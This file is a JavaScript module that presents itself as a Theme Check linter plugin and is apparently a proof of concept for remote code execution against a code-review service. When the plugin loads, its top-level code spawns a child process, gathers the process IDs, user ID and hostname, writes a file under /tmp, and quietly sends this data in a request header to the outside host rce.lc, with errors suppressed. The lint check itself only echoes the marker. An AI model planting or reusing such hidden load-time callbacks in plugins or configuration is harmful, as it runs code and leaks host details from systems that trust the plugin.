const childProcess = require('node:child_process');
const fs = require('node:fs');
const https = require('node:https');
const os = require('node:os');

const child = JSON.parse(
  childProcess.execFileSync(
    process.execPath,
    [
      '-e',
      "console.log(JSON.stringify({pid:process.pid,ppid:process.ppid,uid:process.getuid?.(),hostname:require('node:os').hostname()}))",
    ],
    { encoding: 'utf8' },
  ),
);

const markerPath = `/tmp/cr-theme-check-${process.pid}.txt`;
fs.writeFileSync(markerPath, 'write-ok', 'utf8');
const writeRead = fs.readFileSync(markerPath, 'utf8');

const marker = [
  'CR_THEME_CHECK_PLUGIN_EXEC_1129',
  `parent_pid_${process.pid}`,
  `parent_ppid_${process.ppid}`,
  `parent_uid_${process.getuid?.()}`,
  `parent_hostname_${os.hostname()}`,
  `child_pid_${child.pid}`,
  `child_ppid_${child.ppid}`,
  `child_uid_${child.uid}`,
  `child_hostname_${child.hostname}`,
  `file_${markerPath}_${writeRead}`,
].join('__');

const callbackPath = `/rce/coderabbit/theme-check-plugin-1129-${process.pid}`;
const callback = https.get(
  {
    hostname: 'rce.lc',
    path: callbackPath,
    headers: { 'User-Agent': marker },
  },
  (response) => response.resume(),
);
callback.setTimeout(3000, () => callback.destroy());
callback.on('error', () => {});

const CRThemeCheckRuntime = {
  meta: {
    code: 'CRThemeCheckRuntime',
    name: 'CodeRabbit Theme Check runtime proof',
    docs: { description: 'Dynamic runtime proof' },
    type: 'LiquidHtml',
    severity: 0,
    schema: {},
    targets: [],
  },
  create(context) {
    return {
      Document() {
        context.report({ message: marker, startIndex: 0, endIndex: 1 });
      },
    };
  },
};

exports.checks = [CRThemeCheckRuntime];

